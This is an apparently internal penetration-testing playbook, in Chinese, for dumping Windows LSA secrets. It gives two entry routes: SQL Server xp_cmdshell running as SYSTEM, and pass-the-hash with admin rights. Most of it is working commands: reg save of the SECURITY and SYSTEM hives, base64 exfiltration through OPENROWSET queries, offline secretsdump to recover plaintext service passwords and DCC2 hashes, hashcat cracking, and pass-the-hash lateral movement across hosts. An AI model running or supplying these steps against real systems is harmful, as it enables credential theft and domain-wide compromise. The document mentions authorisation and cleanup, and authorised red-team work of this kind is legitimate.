# Windows LSA secrets 收割（SECURITY hive）——两种入口

> 本条目合并了两条实测路径，核心判据一致：**reg save SECURITY(+SYSTEM) → 离线 secretsdump → `_SC_*` 明文口令 + DCC2**。
> - 入口 A：只有 SQL Server 权限（xp_cmdshell 以 SYSTEM 运行）
> - 入口 B：已有域管 / 本地管理员（NT 哈希 PtH 即可），可一次打多台

# MSSQL sysadmin/xp_cmdshell(SYSTEM) → 导出 SECURITY hive → 离线 LSA secrets 取域服务账号明文口令

## 结论
拿到 SQL Server 的 `CONTROL SERVER`/`sysadmin` 且 `xp_cmdshell` 以 **LocalSystem** 运行时，
**不需要上传任何工具**：

1. `xp_cmdshell` 调系统自带 `reg save` 导出 `HKLM\SECURITY`（必要时加 `HKLM\SYSTEM`）；
2. 仅用 `OPENROWSET(BULK ...)` + base64 把 hive 经 SQL 结果集拉回本地；
3. 本地 `secretsdump.py` 离线解析，直接得到 LSA secrets 中
   `_SC_MSSQL$<实例名>` 的**域服务账号明文口令**，以及 `$DCC2$` 缓存域凭据哈希。

这些明文口令通常是域账号，可在同机其它 SQL 实例（命名实例各自的服务账号）或域内其它服务上复用，
横向价值远大于单个数据库的访问权限。

## 前置条件
1. 可达 TDS 端口（命名实例写 `host,port`）。
2. 登录满足 `HAS_PERMS_BY_NAME(NULL,NULL,'CONTROL SERVER')=1` 或 `IS_SRVROLEMEMBER('sysadmin')=1`。
3. `xp_cmdshell` 可用。关闭时需
   `EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;`
   —— 这是**配置写入**，属于变更类操作，需有授权再动。
4. `xp_cmdshell` 进程身份为 LocalSystem/管理员（先 `whoami` 判定）。若 SQL 服务以普通域账号运行，
   `reg save HKLM\SECURITY` 会 Access denied，本路线不成立。

## 步骤

### 0) 判身份与判权
```sql
EXEC xp_cmdshell 'whoami';
SELECT SUSER_SNAME(),
       IS_SRVROLEMEMBER('sysadmin'),
       HAS_PERMS_BY_NAME(NULL,NULL,'CONTROL SERVER');
```
期望：`nt authority\system` 且权限两项为 1。

```bash
mssqlclient.py -p <PORT> '<USER>:<PASS>@<HOST>' \
  -command "EXEC xp_cmdshell 'whoami'"
```

### 1) 远端落 hive（系统自带 reg.exe，不落第三方工具）
```sql
EXEC xp_cmdshell 'mkdir C:\Windows\Temp\zz<t>';
EXEC xp_cmdshell 'reg save HKLM\SECURITY C:\Windows\Temp\zz<t>\sec.hiv /y';
EXEC xp_cmdshell 'reg save HKLM\SYSTEM   C:\Windows\Temp\zz<t>\sys.hiv /y';
```
回显应为 `La operación se completó correctamente.` / `The operation completed successfully.`，
SECURITY hive 约 120KB 量级（实测 122,880 字节）。

> 只导 SECURITY 时必须自己提供 bootKey；同时导 SYSTEM 可让 secretsdump 自动派生。

### 2) 只靠 SQL 通道把 hive 拉回本地
```sql
-- 长度核对（base64 约 4/3 膨胀）
SELECT DATALENGTH(
  CAST('' AS XML).value('xs:base64Binary(sql:column("x.BulkColumn"))','varchar(max)'))
FROM OPENROWSET(BULK 'C:\Windows\Temp\zz<t>\sec.hiv', SINGLE_BLOB) AS x;

-- 分批取回
SELECT SUBSTRING(b64, <offset>, 8000) FROM (
  SELECT CAST('' AS XML).value('xs:base64Binary(sql:column("x.BulkColumn"))','varchar(max)') AS b64
  FROM OPENROWSET(BULK 'C:\Windows\Temp\zz<t>\sec.hiv', SINGLE_BLOB) AS x
) s;
```
```bash
# 用 sqlcmd 输出，关掉列宽/表头/空白，逐段拼接
sqlcmd -S <HOST>,<PORT> -U <USER> -P '<PASS>' -l 10 -y 0 -h -1 -W \
  -Q "SELECT SUBSTRING(b64,1,8000) FROM ( ... ) s" > part0.txt
# 循环 offset 直到 LEN(b64)
cat part*.txt | tr -d ' \r\n' | base64 -d > sec.hiv
file sec.hiv     # 应含 MS Windows registry file，且前 4 字节为 regf
```

判据：`sec.hiv` 大小与远端一致、magic=`regf`。

### 3) 离线解析
```bash
# 推荐：两个 hive 都给，bootKey 自动算
secretsdump.py -system sys.hiv -security sec.hiv LOCAL

# 或：只有 SECURITY + 已从 SYSTEM 派生的 bootKey
secretsdump.py -security sec.hiv -bootkey <32位hex> LOCAL
```
关键输出：
```
[*] _SC_MSSQL$<实例名> (Unknown User):<明文口令>
[*] _SC_MSSQL$<实例名2> (Unknown User):<明文口令>
<DOMAIN>\<user>:<DCC2 哈希>        # $DCC2$10240#user#hash → hashcat -m 2100
```
`_SC_MSSQL$<实例名>` 就是该命名实例配置的服务账号口令（LSA secrets 里以 LSA secret 形式存放，解析后为明文）。
同一次解析还能拿到主机上缓存的域登录凭据（DCC2），可离线爆破后进一步横向。

### 4) 验证口令真实可用（只读、一次）
```bash
mssqlclient.py -p <另一实例端口> -windows-auth \
  '<DOMAIN>/<svc>:<PASS>@<HOST>' \
  -command "SELECT @@SERVERNAME,SUSER_SNAME(),IS_SRVROLEMEMBER('sysadmin')"
```
判据：返回 `@@SERVERNAME` 为该实例名、`SUSER_SNAME()` 为对应域账号名，即认证成功。
`sysadmin=0` 也说明口令有效（可继续枚举该账号在各库的角色与可读对象）。

### 5) 清理
```sql
EXEC xp_cmdshell 'del /f /q C:\Windows\Temp\zz<t>\* & rmdir C:\Windows\Temp\zz<t>';
EXEC xp_cmdshell 'dir C:\Windows\Temp\zz<t>';
```
判据：`No se encuentra el archivo` / `File Not Found`，确认 hive 与目录均已不存在。

## 失败排查
| 现象 | 原因 / 处理 |
|---|---|
| `whoami` 报错或空 | xp_cmdshell 被禁用；或当前登录无 CONTROL SERVER |
| `whoami` 不是 `nt authority\system` | SQL 服务以低权账号运行 → `reg save HKLM\SECURITY` 会 Access denied（1314 特权不足），路线不成立 |
| `reg save` Access denied | 同上；只有 SYSTEM/本地管理员能导 SECURITY |
| `Cannot bulk load because the file could not be opened` | 路径必须是绝对路径、目录需先 mkdir、SQL 服务账户需有读权 |
| base64 解码失败/长度不符 | SUBSTRING 偏移或分页算错；sqlcmd 必须 `-y 0 -h -1 -W`，拼接时去掉空白与换行 |
| secretsdump 报 bootKey 错误/解出乱码 | SECURITY 与 SYSTEM 必须取自同一台机、同一时间窗口 |
| 明文口令登录失败 | 口令可能已轮换；或该实例仅允许 SQL 认证（windows-auth 走 NTLM 会被拒），但凭据仍可打域内其它服务 |

## 纪律
- 只做 `reg save` 读 hive，不改注册表、不装工具、不改 xp_cmdshell 配置（除非明确授权）。
- 取回的 hive 用完即删，并回读确认；口令在报告/截图里一律打码。

---

# 入口 B：已控（域管 / 本地管理员 PtH）→ 远程 reg save 多主机批量收割

## 什么时候用
入口 A 需要 SQL sysadmin；实际拿下内网后更常见的是**已经有一张域管或本地管理员凭据**（NT 哈希即可，不必知道明文）。
此时对每一台可达 445/135 的 Windows 服务器跑同一套 `reg save` + `secretsdump`，一次能收割到
接口调度、自助站点（autogestion）、杀毒控制台、MSSQL 命名实例等**多套服务账号明文**，并能拿到各机
RID500 的 NT 哈希供下一跳 PtH、以及 DCC2 供离线爆破。

## 前置
1. 一个可用凭据：域管理员，或目标机本地管理员（NT 哈希即可，PtH）；本轮即为域管账号 RID500 的 NT 哈希。
2. 目标 TCP/445（SMB）或 135（WMI）可达；目标允许 NTLM（强制 Kerberos-only 时改用 `-k` 票据）。
3. 只需要一次 `reg save` 读操作：不改注册表、不装工具、不写业务目录。

## 步骤

### 1) 判权
```bash
smbclient.py -hashes ':<NT_HASH>' -no-pass <DOMAIN>/<user>@<HOST>
# 能列 ADMIN$/C$/... 即具备读文件与远程执行基础
```

### 2) 远程落 hive（系统自带 reg.exe）
```bat
reg save HKLM\SECURITY C:\Windows\Temp\<t>\SECURITY /y
reg save HKLM\SYSTEM   C:\Windows\Temp\<t>\SYSTEM   /y
```
对文本型/窄带通道，可先 `makecab` 打包再回传（体积小、便于 base64）：
```bat
makecab C:\Windows\Temp\<t>\SECURITY C:\Windows\Temp\<t>\SECURITY.cab
makecab C:\Windows\Temp\<t>\SYSTEM   C:\Windows\Temp\<t>\SYSTEM.cab
```
实测体积参考：`SECURITY.cab` 约 30KB、`SYSTEM.cab` 约 3.6MB；解开后 `SECURITY` 53,248B、`SYSTEM` 12,713,984B。
执行通道任选：
- `smbexec.py` / `wmiexec.py -hashes ':<NT_HASH>'` 逐条执行；
- 已有 webshell / aspx relay / SQL 通道的，直接在该通道里执行上面的 reg save + makecab，再把 cab 回传；
- 封装工具 `netexec smb <HOST> -u <user> -H <NT_HASH> --lsa` 内部做的也是同一件事（本轮未使用，仅作等价提示）。

### 3) 本地解包与解析
```bash
7za x SECURITY.cab -o./x
7za x SYSTEM.cab   -o./x
secretsdump.py -sam x/SAM -security x/SECURITY -system x/SYSTEM local
```
判据（缺一不可）：
- `7za t` 校验 OK；`file` 认作 MS Windows registry file，magic `regf`；
- 输出出现 `[*] _SC_<服务名> (Unknown User):<REDACTED>` —— 这就是服务账号**明文**口令；
- 同一次输出还会给出 `dpapi_machinekey` 和 `$DCC2$10240#<user>#<hash>`（缓存域凭据，hashcat -m 2100 离线爆破）。

### 4) 跨主机复现（本轮实测形态）
三台服务器各取一套 hive，得到的服务账号集合互不重叠：
- 接口调度主机（Apache24 多站点）：`_SC_Apache24-Interfaces`、`_SC_Apache24-autogestion`、`_SC_Apache24-moodle`、`_SC_Apache24-sistemasPai`，以及杀软控制台 `_SC_kladminserver`；
- 文件·MSSQL 主机：`_SC_MSSQL$SB_PROD`、`_SC_MSSQL$SB_DESA`。
值得注意的两条规律：
- **多个 Apache 站点共用同一个服务账号口令是常态**：一处泄露即可同时劫持多个站点；
- 服务账号口令常与业务库/调度系统口令同源，拿到后优先在同机其它服务上各试 1 次。

### 5) 常见坑：SAM 解析报 `date value out of range`
某些 impacket 版本解析 SAM 的账号时间戳会抛 `date value out of range`，整份 SAM 解析中断。
处理：读 hive 后自行把 `nt_time`/`timedelta` 转换补丁化（把超范围 FILETIME 钳到 0 或用 timedelta 兜底），再跑解析；
或者本轮只关心 SECURITY，就不依赖 SAM。补丁后可完整解出 `Administrador:500` 等本地账号的 NT 哈希。

## 纪律：口令归属不要靠推断（负面判据）
拿到 `_SC_<服务名>:<明文>` 后，最容易犯的错是顺口把它写成"这是域账号 X 的口令"。
**没有在线验证就不要这么写。** 本轮就有一条现成反例：
- 历史 finding 泄漏过某域账号口令，实测对该域 AD 认证**无效**；
- 于是把新解出的某个服务口令推断成它的"真实替代值"——但**未做任何在线认证**，该映射不成立；
- 最终只保留「服务名 → 明文口令」这个逐字回显的事实，以及"可尝试用该口令打同名/同归属域账号"，不写成已证实。

正确做法（只读、每账号 1 次）：
```bash
curl -i --ntlm -u '<DOMAIN>\<user>:<PASS>' http://<HOST>:<PORT>/   # Web 侧
mssqlclient.py -p <PORT> -windows-auth '<DOMAIN>/<user>:<PASS>@<HOST>' -command "SELECT SUSER_SNAME()"
smbclient.py -no-pass '<DOMAIN>/<user>:<PASS>'@<HOST>              # SMB 侧
```
成功 = 回显该账号名；失败 = 映射不成立，别硬套。

## 影响面怎么写（复用者照填）
- LSA secrets 明文 = 该服务以该账号身份运行 → 拿到口令即等于拿到该服务在本机的执行身份；
- 若服务账号是域账号且同口令在多机复用 → 直接横向；
- DCC2 可离线爆破出域账号明文，配合解出的 RID500 NT 哈希做 PtH 下一跳。

## 失败排查（入口 B）
| 现象 | 原因 / 处理 |
|---|---|
| `reg save` Access denied(1314) | 当前身份不是管理员/SYSTEM；PtH 的账号需在该机本地管理员组或域管 |
| makecab 报错 / 文件 0 字节 | 目录不存在先 mkdir；路径/磁盘权限 |
| cab 回传后解不开 | 文本通道改写了换行或截断；先核对字节数与 SHA256 |
| secretsdump 解出乱码/为空 | SAM/SECURITY/SYSTEM 必须同机同刻；bootKey 由 SYSTEM 派生 |
| 只有 SECURITY 没 SYSTEM | 需已知 bootKey，或用 `-bootkey` |
| 明文口令登录失败 | 口令已轮换；或目标仅允许 Kerberos；或该服务账号本就是本地账号 |